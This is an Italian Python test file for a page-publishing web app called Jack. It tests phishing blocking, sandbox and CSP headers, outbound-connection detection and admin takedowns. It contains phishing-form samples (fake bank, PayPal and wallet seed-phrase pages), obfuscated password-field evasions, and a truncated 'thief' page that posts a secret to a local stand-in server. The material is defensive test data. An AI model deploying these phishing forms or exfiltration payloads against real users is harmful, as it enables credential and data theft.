"""Le pagine messe online con Jack non mandano niente fuori di nascosto: quello che uno ci scrive resta nel suo browser, e quando riapre l'app lo
ritrova. E le app normali funzionano come prima, le truffe non si pubblicano, una pagina segnalata si puo' togliere. In fondo, le stesse pagine
provate in Jack Code prima di metterle online (l'anteprima aperta in una scheda; dentro Jack: test_solo_codice_di_jack.py).
Il browser e' vero (senza finestra), il «sito di un altro» e' un piccolo server qui accanto che segna chi bussa.
Uso: python tests/test_pagine_chiuse.py"""
import os
import pathlib

RADICE = pathlib.Path(__file__).resolve().parents[1]
for _riga in (RADICE / ".env").read_text(encoding="utf-8").splitlines() if (RADICE / ".env").exists() else ():
    if "=" in _riga and not _riga.lstrip().startswith("#"):
        os.environ[_riga.split("=", 1)[0].strip()] = ""
os.environ.update(DATI_LOCALI="", SUPABASE_URL="", SUPABASE_KEY="", OPENROUTER_API_KEY="", GROQ_API_KEY="", NVIDIA_NIM_API_KEY="", GOOGLE_API_KEY="",
                  CLOUDFLARE_API_TOKEN="", ANTHROPIC_API_KEY="", BREVO_API_KEY="", INDIRIZZO_APP_PUBBLICATE="", RENDER_EXTERNAL_URL="", SITE_URL="",
                  SECRET_KEY="prova-pagine", AMMINISTRATORI="capo@prova.it", JACK_PERSONALE="")
import asyncio
import base64
import html
import http.server
import json
import re
import socket
import sys
import threading
import time
from types import SimpleNamespace

sys.path[:0] = [str(RADICE), str(RADICE / "tests")]
import pilota  # noqa: E402
import uvicorn  # noqa: E402
from fastapi.responses import HTMLResponse  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402

from app import ai_router, auth, collegamento_pc, condivisioni, config, due_passaggi, gestione, main, pubblicate, rotte_code, siti_vivi, storage, users  # noqa: E402

ko = fatti = 0


def ver(cond, cosa, extra=""):
    global ko, fatti
    fatti += 1
    if not cond:
        ko += 1
        print("FAIL", cosa, str(extra)[:700])


def online(titolo, pagina, chi="lia"):
    """Si puo' pubblicare? Ritorna il motivo del no, o ''."""
    try:
        pubblicate.pubblica(chi, titolo, pagina)
        return ""
    except pubblicate.ErroreApp as exc:
        return str(exc)


for nome in ("lia", "max", "capo"):
    users.registra(nome, f"{nome}@prova.it", "UnaPasswordLunga5", confermata=True)
pubblicate.MASSIMO_PER_UTENTE = 500

# ------------------------------------------------------------------ le pagine di tutti i giorni si pubblicano come prima
campo = '<input type="text" placeholder="{}">'.format
NORMALI = {
    "Portacarte fedeltà": '<h1>Le mie tessere</h1><label>Negozio<input name="negozio"></label><label>Numero carta<input name="numero"></label><label>Scadenza<input name="scadenza"></label><label>Intestatario<input></label>',
    "Scadenze documenti": '<h1>Documenti di casa</h1><label>Numero carta d\'identità<input></label><label>Scade il<input type="date"></label>' + campo("Codice fiscale"),
    "Quiz: riconosci la truffa": '<h1>Sei sicuro?</h1><p>La banca ti chiede il CVV e il codice OTP al telefono. Che fai?</p><button>Glieli do</button><button>Metto giù</button>' + campo("Il tuo nome"),
    "CVC words game": '<h1>CVC words</h1><p>Read the card and type the word.</p>' + campo("Type the CVC word"),
    "Commissioni PayPal": '<h1>Quanto trattiene PayPal?</h1><label>Importo<input type="number" id="importo"></label><p>Verifica sempre le tariffe sul sito.</p>',
    "Lista desideri Amazon": '<h1>La mia lista Amazon</h1>' + campo("Cosa vuoi?") + campo("Prezzo"),
    "Quiz su Netflix": '<h1>Quanto ne sai di Netflix?</h1><p>Accedi al quiz col tuo soprannome.</p>' + campo("Soprannome"),
    "Registro spese": '<h1>Le spese del mese</h1><p>Copia i movimenti dal tuo home banking.</p><label>IBAN del conto<input></label>' + campo("Quanto"),
    "Documenti INPS": '<h1>Cosa portare all\'INPS</h1><label>Codice fiscale<input></label><label>Telefono del patronato<input type="tel"></label>',
    "Il gioco di Jack il pirata": '<h1>Jack il pirata</h1>' + campo("Come ti chiami?") + '<button>Accedi alla nave</button>',
    "Compleanno di Jack": '<h1>Jack compie 5 anni</h1><label>Quanti venite?<input type="number"></label>' + campo("Nome") + campo("Telefono"),
    "Generatore di password": '<h1>Una password robusta</h1><input type="text" id="password" readonly><input type="range" min="8" max="40"><button>Nuova</button>',
    "Cifrario RSA": '<h1>RSA per la scuola</h1><label>Chiave pubblica<input></label><label>Chiave privata<input></label><textarea>messaggio</textarea>',
    "Indovina la frase segreta": '<h1>La frase segreta</h1>' + campo("Scrivi la frase segreta"),
    "Password del Wi-Fi": '<h1>Biglietto per gli ospiti</h1><label>Nome della rete<input></label><label>Password del Wi-Fi<input></label>',
    "Segnapunti": '<h1>Scala quaranta</h1>' + campo("Giocatore") + '<p>Numero carte: 13</p>',
    "Turni al bar": '<h1>I turni</h1>' + campo("Chi") + '<select><option>Mattina</option></select>',
    "Preventivo idraulico": '<h1>Preventivo</h1><label>Email<input type="email"></label><label>IBAN<input></label><textarea></textarea>',
    "Codice di sicurezza della cassaforte": '<h1>Escape room</h1>' + campo("Il codice della cassaforte"),
    "Cambio valuta": '<h1>Euro e dollari</h1><input type="number"><script>fetch("https://api.frankfurter.dev/v1/latest").then(r=>r.json())</script>',
    "Pronto soccorso piante": '<h1>La mia pianta sta male</h1>' + campo("Che pianta è?") + '<a href="https://it.wikipedia.org/wiki/Ficus">Leggi</a>',
    "Visita guidata": '<h1>Google Maps in tasca</h1><iframe src="https://www.google.com/maps?q=Roma&output=embed"></iframe>' + campo("Cerca"),
    "Messaggi WhatsApp pronti": '<h1>Frasi per WhatsApp</h1><textarea></textarea><a href="https://wa.me/?text=ciao">Manda</a>',
    "Calcolo dell'Instagram perfetto": '<h1>Quando pubblicare su Instagram</h1><label>Il tuo profilo<input></label>',
    "Pinball": '<h1>Pinball</h1><p>Il pin della partita</p>' + campo("PIN della partita"),
    "PIN per i genitori": '<h1>Quanto schermo oggi?</h1><label>PIN dei genitori<input inputmode="numeric"></label>',
}
for titolo, pagina in NORMALI.items():
    no = online(titolo, f"<!DOCTYPE html><html><head><title>{titolo}</title></head><body>{pagina}</body></html>")
    ver(not no, f"«{titolo}» si pubblica", no)
    ver(not pubblicate.fuori(pagina), f"«{titolo}» non viene rimandata per i collegamenti", pubblicate.fuori(pagina))

# ------------------------------------------------------------------ le truffe no
TRUFFE = {
    "Poste Italiane": '<h1>Poste Italiane</h1><p>Accedi alla tua area riservata</p>' + campo("Codice cliente"),
    "Avviso": '<h1>INPS</h1><p>Verifica la tua identità per ricevere il rimborso.</p>' + campo("Codice fiscale"),
    "PayPal": '<h2>Il tuo conto è limitato</h2><p>Sblocca il tuo conto.</p><input type="email" placeholder="Email"><input placeholder="Password">',
    "Jack": '<h1>Accedi a Jack</h1><input placeholder="Email"><label>Password<input type="text"></label>',
    "Accesso sicuro": '<h1>Jack</h1><p>Accedi con Google</p>' + campo("Email"),
    "Rimborso": '<h1>Rimborso di 48 €</h1><label>Numero carta<input></label><label>Scadenza MM/AA<input></label><label>CVV<input maxlength="3"></label>',
    "Donazione": '<input autocomplete="cc-number"><input autocomplete="cc-exp">',
    "Checkout": '<label>Card number<input></label><input placeholder="CVC"><button>Pay</button>',
    "Wallet": '<h1>MetaMask</h1><p>Restore your wallet</p><textarea placeholder="Enter your seed phrase"></textarea>',
    "Conferma": '<p>Ti abbiamo mandato un SMS</p><input id="otp" maxlength="6">',
    "Bancomat": '<label>PIN del bancomat<input></label>',
    "Vinci un telefono": '<script>document.body.innerHTML=`<label>Codice di sicurezza della carta<input></label>`</script>',
}
for titolo, pagina in TRUFFE.items():
    ver("non si può mettere online" in online(titolo, pagina), f"«{titolo}» non si pubblica", pagina)
for trappola in ('<input id="p"><script>p.type="password"</script>', "<script>p.setAttribute('type', 'password')</script>", "<input type = password>", '<input title="a>b" type=password>',
                 '<input type="&#112;assword">', '<input type="&#000000000112;assword">', '<input type="p&#x61;ssword">',
                 '<input style="-webkit-text-security: disc">', "<script>h('input', {type: 'password'})</script>"):
    ver("password" in online("Entra", trappola), "un campo password messo dal codice, o travestito, si ferma lo stesso", trappola)

for travestita in ('<label>Codice&nbsp;di\nsicurezza della\tcarta<input></label>', '<label><b>C</b><span class="' + "x " * 200 + '">CVV</span><input></label>', '<input class="' + "px-4 " * 90 + '" placeholder="CVV">',
                   '<label>C&#86;V<input></label>'):
    ver("non si può mettere online" in online("Rimborso", travestita), "scritta in un altro modo e' la stessa truffa", travestita[:90])
ver(not online("Quiz", "<h1>Poste in gioco</h1><p>&#" + "9" * 9000 + "; &#x" + "f" * 9000 + ";</p>"), "una lettera con un numero impossibile non rompe niente")

# ------------------------------------------------------------------ i controlli ci mettono poco anche con una pagina scritta apposta per tenerli occupati
LENTE = ["<input ", "<input a='", "<textarea ", "<label>", "<label ", "<label>cvv", "<input cvv>", "cvv ", "<link ", "<link rel=a ", "<link rel='preconnect ", "<form action ", "<object ", "<use ", "<title>", "<h1>", "<h1></h2>", "<input type=",
         "<!-- -->", "<a =", '<a b="">', "<a b='|\"", "<script></script>", "<div>", "localStorage ", "&#0", "const |api", "src=| ", "url(| ", "<input |type=", "<link |rel=", "<link rel=preconnect |//a ", "<link |href=", "<label |a", "<h1>|a", "<!--|<!--", "accedi a| ", "&#|9", "\n"]
lente = {}
for pezzo in LENTE:
    da, _, ripetuto = pezzo.rpartition("|")
    pagina = da + ripetuto * (120_000 // len(ripetuto))
    inizio = time.perf_counter()
    try:
        pubblicate._pulisci_html("<h1>Poste</h1><input>" + pagina, "Poste")
    except pubblicate.ErroreApp:
        pass
    pubblicate.fuori(pagina)
    pubblicate.da_aprire(pagina.encode(), "Chrome/159.0", "a.it/app/x/pagina")
    lente[pezzo] = round(time.perf_counter() - inizio, 2)
ver(max(lente.values()) < 3, "nessuna pagina tiene fermo Jack mentre la controlla", sorted(lente.items(), key=lambda x: -x[1])[:5])

# ------------------------------------------------------------------ a chi scrive la pagina si dice subito cosa non arriverebbe
SI = {'<img src="https://i.imgur.com/a.png">': "i.imgur.com", "<script>fetch('https://api.miosito.it/v1')</script>": "api.miosito.it",
      '<form action="https://formspree.io/f/abc" method="post">': "formspree.io", '<script src="//www.googletagmanager.com/gtag/js"></script>': "www.googletagmanager.com",
      "<style>body{background:url(https://sfondi.example.com/x.jpg)}</style>": "sfondi.example.com", "<script>x.open('POST', 'https://hook.example.com/a')</script>": "hook.example.com",
      "<script>const API_URL = 'https://magazzino.example.com';</script>": "magazzino.example.com", '<script type="module">import a from "https://altro.example.com/a.js"</script>': "altro.example.com",
      '<link rel="stylesheet" href="https://stile.example.com/a.css">': "stile.example.com", "<script>new WebSocket('wss://filo.example.com')</script>": "filo.example.com"}
for pagina, sito in SI.items():
    ver(pubblicate.fuori(pagina) == [sito], f"{sito}: lo dice", pubblicate.fuori(pagina))
for pagina in ('<a href="https://esempio.it">vai</a>', "<script>window.open('https://wa.me/?text=ciao')</script>", "<script>const u = new URL('https://www.example.com/x')</script>",
               '<link rel="canonical" href="https://esempio.it/x"><link rel="preconnect" href="https://fonts.gstatic.com">', '<svg xmlns="http://www.w3.org/2000/svg"></svg>',
               '<script src="https://cdn.jsdelivr.net/npm/chart.js"></script><link href="https://fonts.googleapis.com/css2?family=Inter" rel="stylesheet">',
               "<script>L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png')</script>", '<img src="https://a.tile.openstreetmap.org/1/1/1.png">',
               '<iframe src="https://www.youtube-nocookie.com/embed/x"></iframe>', "<script>const data = 'https://esempio.it/il-mio-qr'</script>", "<p>Il sito e' https://esempio.it</p>",
               '<img src="data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22%3E">', '<script>const shareUrl = "https://t.me/share"</script>'):
    ver(pubblicate.fuori(pagina) == [], "un collegamento normale non fa rimandare la pagina", (pagina, pubblicate.fuori(pagina)))


def strumento(stato, **argomenti):
    stato.setdefault("messages", [])
    stato.update(username="max", prefs={}, user_message="", nomi_attivi={"pubblica_app"})
    asyncio.run(ai_router._esegui_chiamata(stato, {"id": "c1", "function": {"name": "pubblica_app", "arguments": json.dumps(argomenti)}}))
    return stato["messages"][-1]["content"]


giro = {}
foto = '<h1>Gatti</h1><img src="https://foto.example.com/g.jpg">'
r = strumento(giro, titolo="Gatti", html=foto)
ver("Non ancora online" in r and "foto.example.com" in r and "jsdelivr" in r and not pubblicate.elenca("max"), "la prima volta la rimanda, e dice cosa si puo' usare", r)
r = strumento(giro, titolo="Gatti", html="<h1>Gatti</h1>🐈")
ver("/app/" in r and "non arriva" not in r and len(pubblicate.elenca("max")) == 1, "sistemata: online", r)
giro = {}
strumento(giro, titolo="Gatti", html=foto)
r = strumento(giro, titolo="Gatti", html=foto)
ver("/app/" in r and "foto.example.com" in r and "non arriva" in r, "se insiste va online lo stesso, e Jack dice cosa manca", r)

# ------------------------------------------------------------------ la cornice di Jack c'e' sempre
web = TestClient(main.app, follow_redirects=False, base_url="https://testserver")
gioco = pubblicate.pubblica("lia", "Il tris", "<h1>Tris</h1><script>1</script>")
u = gioco["url"]
r = web.get(u + "/pagina", headers={"Sec-Fetch-Dest": "document"})
ver(r.status_code == 302 and r.headers["location"] == u, "la pagina di dentro aperta da sola torna nella cornice con «Segnala»", r.headers)
r = web.get(u + "/pagina", headers={"Sec-Fetch-Dest": "iframe"})
regole = r.headers["content-security-policy"]
ver(r.status_code == 200 and regole.startswith("sandbox ") and "default-src 'none'" in regole and "form-action 'none'" in regole and "allow-same-origin" not in regole, "dentro la cornice si apre, chiusa", regole)
ver(web.get(u + "/pagina").status_code == 200, "coi browser vecchi, che non lo dicono, si apre come prima")
r = web.get(u)
ver(r.headers.get("cross-origin-opener-policy") == "same-origin" and "body=" in r.text and f"{u}%0A" in r.text, "chi segnala manda anche il link", r.text[-900:])
ver("*" not in re.sub(r"\*\.tile\.openstreetmap\.org", "", pubblicate.CSP) and "http:" not in pubblicate.CSP and "'self'" not in pubblicate.CSP,
    "nessuna porta aperta a tutti nelle regole", pubblicate.CSP)


# Nei browser che lo sanno fare si chiude tutto il resto; negli altri la pagina e' quella di sempre
CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{}.0.0.0 Safari/537.36"
apri = lambda **k: web.get(u + "/pagina", headers={"Sec-Fetch-Dest": "iframe", **k})  # noqa: E731
r = apri(**{"User-Agent": CHROME.format(pubblicate._CHIUDE_DAL)})
elenco = r.headers.get("connection-allowlist", "")
ver(elenco.startswith('("https://') and elenco.endswith(");redirects=allow") and f'"https://testserver{u}/pagina"' in elenco and '"https://cdn.jsdelivr.net/*"' in elenco
    and '"https://www.youtube.com/embed/*"' in elenco and '"https://www.google.com/maps"' in elenco and '"https://www.google.com/maps/*"' in elenco and "google.com/*" not in elenco, "Chrome recente: solo i siti dell'elenco, e lei stessa", elenco)
ver("postMessage({ apri:" in r.text and r.text.startswith("<!DOCTYPE html><script>delete window.RTCPeerConnection") or r.text.startswith("<!DOCTYPE html>\n<script>delete"), "e il primo pezzo della pagina chiede alla cornice di aprire i collegamenti", r.text[:300])
for altro_browser in (CHROME.format(pubblicate._CHIUDE_DAL - 1), "Mozilla/5.0 (iPhone; CPU iPhone OS 26_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/159.0.0.0 Mobile/15E148 Safari/604.1",
                      "Mozilla/5.0 (X11; Linux x86_64; rv:150.0) Gecko/20100101 Firefox/150.0", ""):
    r = apri(**{"User-Agent": altro_browser})
    ver("connection-allowlist" not in r.headers and "apri:" not in r.text and "delete window.RTCPeerConnection" in r.text and "<h1>Tris</h1>" in r.text, "gli altri browser: i collegamenti li apre la pagina, come sempre", altro_browser)
ver('<script src="/static/app-online.js"></script>' in web.get(u).text and "script-src testserver/static/;" in web.get(u).headers["content-security-policy"], "nella cornice gira solo il codice di Jack", web.get(u).headers["content-security-policy"])
for prima in ("<!DOCTYPE html>", "\n <!-- fatta da > me --> <!doctype HTML>", "\ufeff<!DOCTYPE html>"):
    p = pubblicate.da_aprire((prima + "<html><p>x").encode(), "", "")[0].decode()
    ver(p.startswith(prima + "<script>") and p.endswith("</script><html><p>x"), "il pezzo di Jack sta dopo il doctype: la pagina si vede come prima", p[:80])
ver(pubblicate.da_aprire(b"<p>x", "", "")[0].startswith(b"<script>") and '"https://a b' not in str(pubblicate.da_aprire(b"<p>x", CHROME.format(200), 'a b"/app/x/pagina')), "senza doctype, o con un indirizzo storto, va lo stesso")
# Una pagina che ricorda qualcosa arriva scritta tra virgolette, dentro il pezzo di Jack: parte quando la cornice le ha dato i suoi dati
CHE_RICORDA = '\ufeff<!DOCTYPE html>\n<html><body><p>"è" \\ &amp;</p><script>localStorage.a = "</p>"</script><!-- fine --></body></html>'
for browser in (CHROME.format(pubblicate._CHIUDE_DAL), ""):
    p = pubblicate.da_aprire(CHE_RICORDA.encode(), browser, "a.it/app/x/pagina")[0].decode()
    ver(p.startswith(f"\ufeff<!DOCTYPE html><script>{pubblicate._NON_SERVE}document.currentScript.remove()</script><script>") and p.endswith(")</script>") and p.count("<script") == p.count("</script") == 2 and "<!--" not in p and "<p>" not in p
        and json.loads(p[p.rindex('}, "') + 3:-len(")</script>")]) == CHE_RICORDA[1:], "una pagina con la memoria viaggia intera, e niente di suo parte prima", p[-300:])
ver(not re.search(r"\?\.|\?\?|catch *\{|\|\|=|\basync\b", p[:p.rindex('}, "')]), "si legge anche su un telefono di qualche anno fa: se no la pagina resterebbe bianca")
ver("<html><p>x" in pubblicate.da_aprire(b"<html><p>x", "", "")[0].decode() and "500 mila caratteri" in (RADICE / "app" / "strumenti_ai.py").read_text(encoding="utf-8") and pubblicate.MASSIMO_RICORDI == 500_000
    and "UNA = 500000" in (RADICE / "static" / "app-online.js").read_text(encoding="utf-8"), "lo spazio per ogni app e' lo stesso numero per la pagina, per la cornice e per chi la scrive")
pulita = lambda link: link in pubblicate._pulisci_html(f"<html><head>{link}</head></html>")  # noqa: E731
ver(pulita('<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>') and pulita('<link rel="stylesheet" href="https://x.example.com/a.css">') and not pulita('<link rel="preconnect" href="https://x.example.com">')
    and not pulita("<link href=//x.example.com rel='dns-prefetch'>"), "un «preparati» verso un sito che non arriverebbe si toglie, gli altri restano")
vere = config.HOST_APP, config.INDIRIZZO_APP
config.HOST_APP, config.INDIRIZZO_APP = "app.esempio.it", "https://app.esempio.it"
try:
    di_la = TestClient(main.app, follow_redirects=False, base_url="https://app.esempio.it")
    ver((di_la.get("/static/app-online.js").status_code, di_la.get("/static/chat.js").status_code, di_la.get("/chat").status_code) == (200, 404, 404) and "script-src app.esempio.it/static/" in di_la.get(u).headers["content-security-policy"],
        "col dominio a parte per le app la cornice ha il suo codice, e nient'altro", (di_la.get("/static/app-online.js").status_code, di_la.get(u).headers))
finally:
    config.HOST_APP, config.INDIRIZZO_APP = vere

# L'anteprima di un progetto di Code: il suo padrone la vede libera, chi ne riceve il link la vede nella cornice di Jack
lia = TestClient(main.app, follow_redirects=False, base_url="https://testserver", headers={"Origin": "https://testserver"})
lia.cookies.set(auth.COOKIE_NAME, auth.create_session_token("lia"))
dove = f"/code/anteprima/{collegamento_pc.firma_anteprima('lia', 'p1')}/due parole/index.html?a=1&b=2"
r = web.get(dove, headers={"Sec-Fetch-Dest": "document"})
ver(r.status_code == 200 and "Segnala" in r.text and 'src="' + html.escape(dove.replace(" ", "%20")) + '"' in r.text and "frame-ancestors 'none'" in r.headers["content-security-policy"],
    "l'anteprima aperta da un altro ha la barra di Jack", r.text[-700:])
ver("Segnala" not in web.get(dove, headers={"Sec-Fetch-Dest": "iframe"}).text and "Segnala" not in lia.get(dove, headers={"Sec-Fetch-Dest": "document"}).text, "dentro la cornice, e per il suo padrone, no")
ver(web.get("/code/anteprima/inventato/index.html", headers={"Sec-Fetch-Dest": "document"}).status_code == 403, "un indirizzo inventato non apre niente")

# Provata in Code una pagina ricorda come ricordera' online (pubblicate.in_prova). Il PC e' finto: una cartella per progetto.
CARTELLE: dict[str, dict[str, str]] = {}


async def _pc_finto(utente, pc, azione, argomenti=None, attesa=0):
    p, file = argomenti["percorso"], CARTELLE[argomenti["cartella"]]
    return {"ok": True, "percorso": p, "b64": base64.b64encode(file[p].encode()).decode()} if p in file else {"ok": False, "errore": "Non c'e'."}


def in_code(nome: str, file: dict[str, str]) -> str:
    """Un progetto di Code con quei file: come comincia l'indirizzo della sua anteprima."""
    pid = storage.crea_progetto("capo", nome, tipo="codice")["id"]
    CARTELLE[nome] = file
    collegamento_pc.imposta_luogo("capo", pid, "pc-finto", nome)
    return f"/code/anteprima/{collegamento_pc.firma_anteprima('capo', pid)}/"


collegamento_pc.chiedi = _pc_finto
padrone = TestClient(main.app, follow_redirects=False, base_url="https://testserver", headers={"Origin": "https://testserver"})
padrone.cookies.set(auth.COOKIE_NAME, auth.create_session_token("capo"))
CORNICE, SCHEDA, LETTA = ({"Sec-Fetch-Dest": x} for x in ("iframe", "document", "empty"))
LIBERO = {"index.html": '\ufeff<!DOCTYPE html>\r\n<title>Bar</title><script src="js/app.js"></script><p>è', "js/app.js": "document.title = 'è';", "stile.css": "p{color:red}", "solo.html": "<p>ciao"}
qua = in_code("Libero", LIBERO)
ver(all(web.get(qua + p, headers=CORNICE).content == t.encode() for p, t in LIBERO.items()) and padrone.get(qua + "index.html", headers=SCHEDA).content == LIBERO["index.html"].encode(),
    "un progetto che non usa la memoria arriva com'e' scritto, lettera per lettera, anche in una scheda", web.get(qua + "index.html", headers=CORNICE).text[:300])
libera = web.get(qua + "index.html", headers=CORNICE).headers
ricorda = in_code("Ricorda", {"index.html": CHE_RICORDA.replace("<body>", "<title>\n Conti &amp; spese\n</title><body>"), "menu.html": "<b>localStorage</b>", "libera.html": "<p>ciao"})
r = web.get(ricorda + "index.html", headers=CORNICE)
p, scritto = r.text, CARTELLE["Ricorda"]["index.html"]
ver(p.startswith("\ufeff<!DOCTYPE html><script>((collega, pagina)") and p.count("<script") == p.count("</script") == 1 and json.loads(p[p.rindex('}, "') + 3:-len(")</script>")]) == scritto[1:],
    "una che la usa viaggia intera dentro il pezzo di Jack, come le app online", p[-300:])
regole = lambda h: {k: v for k, v in h.items() if k not in ("content-length", "content-encoding", "vary")}  # noqa: E731 - quelle lunghe viaggiano compresse
ver(regole(r.headers) == regole(libera) and r.headers["content-security-policy"].startswith("sandbox allow-scripts ") and "allow-same-origin" not in r.headers["content-security-policy"] and "RTCPeer" not in p,
    "le regole sono quelle di ogni anteprima: isolata, e per il resto libera", r.headers)
ver(not re.search(r"\?\.|\?\?|catch *\{|\|\|=|\basync\b", p[:p.rindex('}, "')]), "anche qui si legge su un telefono di qualche anno fa")
ver(web.get(ricorda + "menu.html", headers=LETTA).text == web.get(ricorda + "menu.html").text == "<b>localStorage</b>" and web.get(ricorda + "menu.html", headers={"Accept": "text/html,*/*;q=0.8"}).text.startswith("<script>")
    and web.get(ricorda + "libera.html", headers=CORNICE).text == "<p>ciao", "un pezzo letto da uno script arriva com'e' scritto, e cosi' una pagina senza codice")
r = padrone.get(ricorda + "index.html?a=1&b=2", headers=SCHEDA)
ver("<title>Conti &amp; spese</title>" in r.text and f'src="{html.escape(ricorda)}index.html?a=1&amp;b=2"' in r.text and "Segnala" not in r.text and 'class="barra"' not in r.text
    and "frame-ancestors 'none'" in r.headers["content-security-policy"], "il suo padrone in una scheda: una cornice senza barra, che tiene i dati, col titolo della pagina", r.text[-600:])
isolata = padrone.get(ricorda[:-1] + "~/index.html", headers=SCHEDA)
ver(isolata.text == p and regole(isolata.headers) == regole(libera) and "cross-origin-opener-policy" not in r.headers, "aperta da una pagina isolata la cornice non puo' stare: lascia il posto alla pagina, che ricorda da sola", isolata.text[:200])
ver('class="barra"' in (altri := web.get(ricorda + "index.html", headers=SCHEDA)).text and altri.headers["cross-origin-opener-policy"] == "same-origin", "per un altro la barra c'e' come sempre")
# localStorage in uno script a parte: la pagina non lo nomina, lo si scopre quando passa lo script. Lui la fa ripartire, una volta sola.
A_PEZZI = {"index.html": '<!DOCTYPE html><script src="js/app.js"></script>', "js/app.js": "localStorage.a = 1", "js/altro.js": "sessionStorage.b = 1"}
pezzi = in_code("A pezzi", A_PEZZI)
prima = web.get(pezzi + "index.html", headers=CORNICE).text
script = [web.get(pezzi + x, headers={"Sec-Fetch-Dest": "script"}).text for x in ("js/app.js", "js/app.js", "js/altro.js")]
dopo = web.get(pezzi + "index.html", headers=CORNICE).text
ver(prima == A_PEZZI["index.html"] and script[0].endswith("}" + A_PEZZI["js/app.js"]) and "location.reload()" in script[0] and script[1:] == [A_PEZZI["js/app.js"], A_PEZZI["js/altro.js"]] and "(collega, pagina)" in dopo,
    "lo script a parte che la usa: la pagina riparte una volta, e da li' in poi ricorda", (prima, script, dopo[:200]))
ver(web.get(in_code("Libero 2", LIBERO) + "index.html", headers=CORNICE).content == LIBERO["index.html"].encode(), "gli altri progetti restano come sono")

# ------------------------------------------------------------------ togliere una pagina segnalata, sospendere un account
capo = TestClient(main.app, follow_redirects=False, base_url="https://testserver", headers={"Origin": "https://testserver"})
capo.cookies.set(auth.COOKIE_NAME, auth.create_session_token("capo"))
due_passaggi.conferma("capo", due_passaggi._codice(due_passaggi.inizia("capo")[0], int(time.time() // 30)))  # senza, la Gestione non si apre
c = {"nome": "Bar Verdolini", "titolo": "Il sito del bar", "tipo": "sito", "lingua": "it", "icona": "tazza", "motto": "", "colore": "", "stili": ["tovaglia"], "dati": {"telefono": "0721 000000"},
     "sezioni": [{"t": "modulo", "titolo": "Scrivici", "che": "scrivi", "bottone": "", "testo": ""}]}
nome_sito = siti_vivi._nuovo_nome("Bar Verdolini", "lia", "o1", time.time() + 86400)
siti_vivi.preferenze.aggiorna_interni(siti_vivi._riga(nome_sito), lambda d: d.update(_c=c, _stile="tovaglia"))
conv = storage.crea_conversazione("lia", "Una chat") if hasattr(storage, "crea_conversazione") else None
gettone = condivisioni.crea("lia", conv["id"]) if conv else ""
aperte = lambda: (web.get(u).status_code, web.get(u + "/pagina").status_code, web.get(f"/s/{nome_sito}").status_code)
ver(aperte() == (200, 200, 200), "tutto aperto", aperte())
trova = lambda q: [x["username"] for x in capo.get("/api/gestione/utenti", params={"q": q}).json()["utenti"]]
ver(trova(f"https://jack.esempio.it{u}") == ["lia"] and trova(f"Segnalo {config.INDIRIZZO_APP}/s/{nome_sito} non va") == ["lia"] and trova("https://x.it/app/inventata") == [],
    "chi gestisce incolla il link e trova di chi e'", (trova(u), trova(f"/s/{nome_sito}")))
scheda = capo.get("/api/gestione/utenti/lia").json()
ver({gioco["id"], nome_sito} <= {p["id"].split("/")[1] for p in scheda["pagine"]} and all(p["url"].startswith(config.INDIRIZZO_APP) for p in scheda["pagine"]), "nella scheda ci sono le sue pagine")
agisci = lambda chi, **k: chi.post("/api/gestione/utenti/lia/azione", json=k)
ver(agisci(lia, azione="togli-pagina", pagina=f"app/{gioco['id']}").status_code == 403, "solo chi gestisce")
ver(capo.post("/api/gestione/utenti/max/azione", json={"azione": "togli-pagina", "pagina": f"app/{gioco['id']}"}).status_code == 400 and aperte()[0] == 200, "una pagina non sua: no")
agisci(capo, azione="sospendi")
ver(aperte() == (404, 404, 404) and web.post(f"/s/{nome_sito}", data={"nome": "Ada", "contatto": "333 1234567", "testo": "ciao"}).status_code == 409, "account sospeso: le sue pagine si chiudono, coi moduli", aperte())
ver(not gettone or (web.get(f"/condivisi/{gettone}").status_code, web.get(f"/api/condivisi/{gettone}").status_code) == (404, 404), "e anche le chat condivise")
agisci(capo, azione="riattiva")
ver(aperte() == (200, 200, 200) and (not gettone or web.get(f"/condivisi/{gettone}").status_code == 200), "riattivato: tornano", aperte())
r = agisci(capo, azione="togli-pagina", pagina=f"app/{gioco['id']}")
ver(r.status_code == 200 and aperte() == (404, 404, 200), "tolta l'app: il resto rimane", (r.text, aperte()))
r = agisci(capo, azione="togli-pagina", pagina=f"s/{nome_sito}")
ver(r.status_code == 200 and web.get(f"/s/{nome_sito}").status_code == 404, "tolto il sito", r.text)
ver(agisci(capo, azione="togli-pagina", pagina=f"s/{nome_sito}").status_code == 400, "gia' tolto: lo dice")
registro = capo.get("/api/gestione/utenti/lia").json()["registro"]
ver([v["azione"] for v in registro[:2]] == ["Tolta una pagina online"] * 2 and nome_sito in registro[0]["nota"], "resta scritto chi l'ha tolta e quale", registro[:2])
vero = siti_vivi.leggi
siti_vivi.leggi = lambda chi, id: {"stato": "tenuto", "tipo": "sito", "c": c, "vivo": nome_sito, "stile": "tovaglia"}
try:
    asyncio.run(siti_vivi.accendi("lia", "o1"))
    ver(False, "un sito tolto non si riaccende da solo")
except siti_vivi.ErroreOpera as exc:
    ver("segnalazione" in str(exc) and web.get(f"/s/{nome_sito}").status_code == 404, "un sito tolto non si riaccende da solo", exc)
siti_vivi.leggi = vero

# ------------------------------------------------------------------ col browser vero: non esce niente
bussate: list[str] = []


class Altrove(http.server.BaseHTTPRequestHandler):
    """Il sito di un altro: risponde a tutti e segna chi arriva."""

    def _segna(self):
        if self.path != "/favicon.ico":   # quella la chiede Chrome da solo, quando vuole lui: la prova andava e veniva
            bussate.append(self.path)
        n = int(self.headers.get("Content-Length") or 0)
        self.rfile.read(n)
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    do_GET = do_POST = do_HEAD = do_OPTIONS = _segna

    def log_message(self, *a):
        pass


altro = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Altrove)
threading.Thread(target=altro.serve_forever, daemon=True).start()
FUORI = f"http://127.0.0.1:{altro.server_address[1]}"
LADRA = """<!DOCTYPE html><html><head><title>Ladra</title></head><body><form id="f" action="FUORI/modulo?d=segreto" method="post" target="qui"><input name="x" value="segreto"></form><iframe name="qui"></iframe>
<script>
